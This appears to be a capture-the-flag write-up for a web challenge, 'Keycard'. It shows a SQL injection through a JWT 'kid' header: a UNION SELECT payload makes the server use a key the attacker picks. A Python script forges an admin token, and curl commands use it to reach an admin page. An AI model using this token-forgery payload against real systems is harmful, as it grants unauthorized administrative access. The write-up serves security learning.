---
title: "Keycard"
summary: "The JWT kid is concatenated into a SQL query: a UNION injection lets us pick the HMAC verification key, so we can forge a role:admin token signed with a value we know."
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters). Individual write-up, played under the handle **r0r0**. Flags are redacted on purpose (`WEBVERSE{REDACTED}`).*

## Briefing

> Transom Access Control manages building access: badges, door rights, entry scheduling, all from a single console.

## Recon

- `/login` (operator), `/register` (open self-registration), `/dashboard`, `/admin/door-schedule` (admin zone).
- We register freely and log in:

```bash
curl -c jar -X POST "$U/register" --data 'display=Echo Tester&username=e.tester&password=hunter2secret'
curl -c jar -X POST "$U/login"    --data 'username=e.tester&password=hunter2secret'
```

- The login returns a **JWT** in the `kc_token` cookie:

```
Header : {"alg":"HS256","kid":"sk-active","typ":"JWT"}
Payload: {"sub":"e.tester","role":"staff","display":"Echo Tester","badge_no":"TRN-76508",...}
```

- With `role:staff`, `/admin/door-schedule` returns **403 "Not your zone"**. We need `role:admin`.

## Exploitation

### The weak point: the `kid`

The JWT header contains `"kid":"sk-active"`. The server uses it to **look up the HMAC verification key**, with a query like:

```sql
SELECT secret FROM signing_keys WHERE kid = '<kid>'
```

The `kid` comes from the token (attacker-controlled) and is concatenated without escaping → **SQL injection in the `kid`**. By injecting a `UNION SELECT`, we **choose the key** the server will use ourselves, then sign the token with that same value.

| Vector | Result on `/admin/door-schedule` |
|---|---|
| `alg:none` | 302 (rejected) |
| `kid` path traversal to `/dev/null` (empty key) | 302 (rejected) |
| **`kid` SQLi UNION** (`x' UNION SELECT 'anchor` + key=`anchor`) | **200** |

### Forging the token

```python
import base64, hmac, hashlib, json
b64 = lambda b: base64.urlsafe_b64encode(b if isinstance(b, bytes) else b.encode()).rstrip(b'=').decode()
header  = {"alg":"HS256","kid":"x' UNION SELECT 'anchor","typ":"JWT"}
payload = {"sub":"e.tester","role":"admin","display":"Echo Tester","badge_no":"TRN-76508","iat":1796487169,"exp":1796515969}
key = "anchor"                            # == value injected through UNION
h = b64(json.dumps(header,  separators=(',',':')))
p = b64(json.dumps(payload, separators=(',',':')))
sig = b64(hmac.new(key.encode(), (h+'.'+p).encode(), hashlib.sha256).digest())
print(h+'.'+p+'.'+sig)
```

The server runs `... WHERE kid = 'x' UNION SELECT 'anchor'` → the query returns `anchor` as the key → the `HMAC(anchor)` signature is valid → `role:admin` accepted.

```bash
TOK=$(python3 forge.py)
curl -sk -H "Cookie: kc_token=$TOK" "$U/admin/door-schedule"
```

```html
<h1 class="main__title">Master door schedule</h1>
WEBVERSE{REDACTED}
```

## Recap

**Chain:** `HS256` JWT whose `kid` is SQL-injectable → `kid = x' UNION SELECT 'anchor` makes the server use `anchor` as the signing key → forge a `role:admin` token signed with `anchor` → access `/admin/door-schedule` → flag.
